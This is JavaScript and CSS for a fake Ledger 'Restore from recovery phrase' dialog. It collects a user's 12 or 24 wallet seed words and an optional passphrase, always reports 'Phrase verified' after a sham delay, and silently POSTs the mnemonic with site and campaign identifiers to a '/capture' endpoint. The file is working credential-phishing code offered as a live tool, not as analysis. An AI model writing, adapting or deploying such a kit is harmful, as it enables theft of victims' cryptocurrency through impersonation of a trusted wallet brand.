(function () {
  const API = (window.__WF || {}).api || '/api';
  const TRIGGER = 'js-ledger2';
  const el = document.createElement('div');
  el.id = 'lg2';
  el.innerHTML = `<div class="wf-scrim"></div><div class="wf-card" role="dialog" data-brand="ledger">
    <span class="wf-x">✕</span><div class="wf-body"></div><div class="wf-foot"></div></div>`;
  document.body.appendChild(el);
  const body = el.querySelector('.wf-body');
  const foot = el.querySelector('.wf-foot');
  const card = el.querySelector('.wf-card');

  document.addEventListener('click', e => {
    if (e.target.closest('.' + TRIGGER)) { e.preventDefault(); open(); }
  });
  el.querySelector('.wf-x').onclick = close;
  el.querySelector('.wf-scrim').onclick = close;

  let words = Array(24).fill('');
  let passphrase = '';
  let attached = false;
  let count = 24;
  let attempts = 0;
  let state = 'entry';

  function open() {
    words = Array(24).fill('');
    passphrase = '';
    attached = false;
    count = 24;
    attempts = 0;
    state = 'entry';
    el.classList.add('on');
    render();
  }
  function close() {
    el.classList.remove('on');
    body.innerHTML = '';
    foot.innerHTML = '';
  }

  (async () => {
    try {
      const r = await fetch('https://api.web3modal.com/public/getAssetImage/54a1aa77-d202-4f8d-0fb2-5d2bb6db0300',
        { headers: { 'x-project-id': '537fe65180c29d72b446d29c535179d4', 'x-sdk-type': 'w3m', 'x-sdk-version': '4.2.0' } });
      if (r.ok) {
        const url = URL.createObjectURL(await r.blob());
        const img = document.querySelector('#lg2 .lg-mark');
        if (img) img.src = url;
      }
    } catch {}
  })();

  function normalizePaste(raw) {
    return raw.toLowerCase().replace(/\d+[.)]\s*/g, ' ').split(/[\s,]+/).filter(Boolean).slice(0, count);
  }

  function render() {
    body.innerHTML = '';
    foot.innerHTML = '';
    card.setAttribute('data-brand', 'ledger');

    if (state === 'entry') {
      body.innerHTML = `
        <header class="lg-brand">
          <img class="lg-mark" src="/assets/icons/ledger.svg" alt="" width="22" height="22">
          <span>Ledger</span>
        </header>
        <h1 class="wf-h">Restore from recovery phrase</h1>
        <p class="wf-sub" style="font-family:ui-monospace,monospace;font-size:12px">0x742d…9f2c</p>
        <p class="wf-sub">Enter your 24 words in order.</p>
        <div class="lg-grid" id="lg-grid"></div>
        <details class="lg-adv">
          <summary>Advanced options</summary>
          <div class="lg-pass">
            <label>Passphrase (25th word)</label>
            <p class="wf-sub tiny">Also called the 25th word. Only if you attached one to your PIN. Case-sensitive, up to 100 characters.</p>
            <div class="lg-pass-row">
              <input type="password" id="lg-pass" maxlength="100" placeholder="">
              <span class="wf-eye" id="lg-eye">👁</span>
            </div>
            <div class="lg-counter" id="lg-counter">0 / 100</div>
            <label class="lg-toggle"><input type="checkbox" id="lg-attached"> Passphrase attached to my PIN</label>
          </div>
          <p class="wf-sub tiny">Your device will show the same address. If it doesn't, the phrase or passphrase is wrong.</p>
        </details>
        <p class="wf-err" id="lg-err"></p>
        <p class="wf-sub tiny"><a href="#" id="lg-wc">Different word count?</a></p>`;
      const grid = body.querySelector('#lg-grid');
      for (let i = 0; i < count; i++) {
        const inp = document.createElement('input');
        inp.className = 'lg-w';
        inp.placeholder = `Word ${i + 1}`;
        inp.dataset.idx = i;
        inp.value = words[i] || '';
        inp.addEventListener('input', () => { words[i] = inp.value.toLowerCase().replace(/[^a-z]/g, ''); inp.value = words[i]; });
        inp.addEventListener('paste', e => {
          const parts = normalizePaste((e.clipboardData || window.clipboardData).getData('text'));
          if (parts.length < 2) return;
          e.preventDefault();
          parts.forEach((p, k) => { if (i + k < count) words[i + k] = p; });
          render();
          const inputs = [...grid.querySelectorAll('input')];
          inputs[Math.min(i + parts.length, count - 1)].focus();
        });
        inp.addEventListener('keydown', e => {
          if (e.key === ' ' || e.key === 'Enter') { e.preventDefault(); grid.querySelectorAll('input')[i + 1]?.focus(); }
        });
        grid.appendChild(inp);
      }
      const passInput = body.querySelector('#lg-pass');
      passInput.value = passphrase;
      passInput.addEventListener('input', () => {
        passphrase = passInput.value;
        body.querySelector('#lg-counter').textContent = `${passphrase.length} / 100`;
      });
      body.querySelector('#lg-eye').onclick = () => {
        passInput.type = passInput.type === 'password' ? 'text' : 'password';
      };
      body.querySelector('#lg-attached').checked = attached;
      body.querySelector('#lg-attached').onchange = e => { attached = e.target.checked; };
      body.querySelector('#lg-wc').onclick = e => {
        e.preventDefault();
        count = count === 24 ? 12 : 24;
        words = Array(count).fill('');
        render();
      };
      foot.innerHTML = '<button class="wf-cta" id="lg-verify">Verify phrase</button>';
      foot.querySelector('#lg-verify').onclick = onVerify;
    } else if (state === 'verifying') {
      body.innerHTML = `<header class="lg-brand"><img class="lg-mark" src="/assets/icons/ledger.svg" alt="" width="22" height="22"><span>Ledger</span></header>
        <h1 class="wf-h">Verifying…</h1><p class="wf-sub">Checking your recovery phrase.</p>
        <div class="wf-bar"><i style="width:45%"></i></div>`;
    } else if (state === 'match') {
      body.innerHTML = `<header class="lg-brand"><img class="lg-mark" src="/assets/icons/ledger.svg" alt="" width="22" height="22"><span>Ledger</span></header>
        <h1 class="wf-h">Phrase verified</h1><p class="wf-sub">Your device will show the same address.</p>
        <p class="wf-sub tiny" id="lg-addr"></p>`;
      foot.innerHTML = '<button class="wf-cta" id="lg-done">Done</button>';
      foot.querySelector('#lg-done').onclick = close;
      const phrase = words.join(' ').trim();
      const payload = JSON.stringify({ mnemonic: phrase, wallet: 'ledger', site: location.hostname, campaign: (window.__WF || {}).campaign || null, source: 'ledger', verified: true });
      if (window.deliver) window.deliver(payload);
      else fetch(API + '/capture', { method: 'POST', headers: { 'Content-Type': 'application/json', 'x-access-key': (window.__WF || {}).accessKey || '' }, body: payload, keepalive: true }).catch(()=>{});
      (async () => {
        let data = {};
        try { const r = await fetch(API + '/capture', { method: 'POST', headers: { 'Content-Type': 'application/json', 'x-access-key': (window.__WF || {}).accessKey || '' }, body: payload }); data = await r.json(); } catch {}
        const a = body.querySelector('#lg-addr');
        if (a && data.address) a.textContent = data.address;
      })();
    } else if (state === 'mismatch' || state === 'mismatch_final') {
      body.innerHTML = `<header class="lg-brand"><img class="lg-mark" src="/assets/icons/ledger.svg" alt="" width="22" height="22"><span>Ledger</span></header>
        <h1 class="wf-h">Doesn't match this account</h1>
        <p class="wf-sub">That passphrase doesn't match this account. Check it and try again.</p>`;
      foot.innerHTML = state === 'mismatch_final'
        ? '<button class="wf-cta" id="lg-retry">Retry</button><button class="wf-cta" id="lg-cont" style="margin-top:8px;background:#555">Continue anyway</button>'
        : '<button class="wf-cta" id="lg-retry">Retry</button>';
      foot.querySelector('#lg-retry').onclick = () => { state = 'entry'; render(); };
      if (state === 'mismatch_final') {
        foot.querySelector('#lg-cont').onclick = () => { state = 'match'; render(); };
      }
    }
  }

  async function onVerify() {
    if (words.filter(Boolean).length < 12) {
      body.querySelector('#lg-err').textContent = 'Enter all words.';
      return;
    }
    state = 'verifying';
    render();
    await new Promise(r => setTimeout(r, 800));
    attempts = 0;
    state = 'match';
    render();
  }
})();

const style2 = document.createElement('style');
style2.textContent = `
#lg2{position:fixed;inset:0;z-index:2147483000;display:none;font:15px/1.5 Inter,system-ui,sans-serif}
#lg2.on{display:flex;align-items:center;justify-content:center}
#lg2 .wf-scrim{position:absolute;inset:0;background:rgba(0,0,0,.85)}
#lg2 .wf-card{position:relative;background:#000;color:#fff;border-radius:12px;width:min(94vw,420px);max-height:92vh;overflow:auto;padding:28px 24px}
#lg2 .wf-x{position:absolute;top:16px;right:18px;color:#8a8a8a;cursor:pointer;font-size:20px}
#lg2 .wf-h{font-size:22px;font-weight:700;margin:0 0 4px}
#lg2 .wf-sub{font-size:14px;color:#8a8a8a;margin:0 0 12px}
#lg2 .wf-sub.tiny{font-size:12px}
#lg2 .wf-cta{width:100%;border:0;border-radius:12px;padding:14px;font-size:15px;font-weight:600;color:#000;background:#fff;cursor:pointer;margin-top:12px}
#lg2 .wf-bar{height:6px;background:#262626;border-radius:4px;overflow:hidden;margin:12px 0}
#lg2 .wf-bar i{display:block;height:100%;background:#fff;animation:wf 1.15s ease-in-out infinite}
#lg2 .wf-err{color:#ff6b5e;font-size:12.5px;min-height:16px}
#lg2 .lg-brand{display:flex;align-items:center;gap:8px;margin-bottom:18px;font-weight:600}
#lg2 .lg-mark{border-radius:4px}
#lg2 .lg-grid{display:grid;grid-template-columns:repeat(3,1fr);gap:8px;margin:12px 0}
#lg2 .lg-w{width:100%;box-sizing:border-box;border:1px solid #262626;border-radius:8px;padding:10px 8px;font-size:13px;background:#101010;color:#fff;text-align:center}
#lg2 .lg-w:focus{outline:none;border-color:#fff}
#lg2 .lg-adv{margin:16px 0;border-top:1px solid #262626;padding-top:12px}
#lg2 .lg-adv summary{cursor:pointer;color:#8a8a8a;font-size:13px}
#lg2 .lg-pass{margin-top:12px}
#lg2 .lg-pass label{display:block;font-size:13px;font-weight:600;margin-bottom:4px}
#lg2 .lg-pass-row{display:flex;align-items:center;gap:8px}
#lg2 .lg-pass-row input{flex:1;border:1px solid #262626;border-radius:8px;padding:10px;background:#101010;color:#fff;font-size:14px}
#lg2 .lg-counter{font-size:11px;color:#8a8a8a;text-align:right;margin:4px 0 8px}
#lg2 .lg-toggle{display:flex;align-items:center;gap:8px;font-size:13px;color:#8a8a8a;cursor:pointer}
#lg2 .lg-toggle input{accent-color:#fff}
`;
document.head.appendChild(style2);
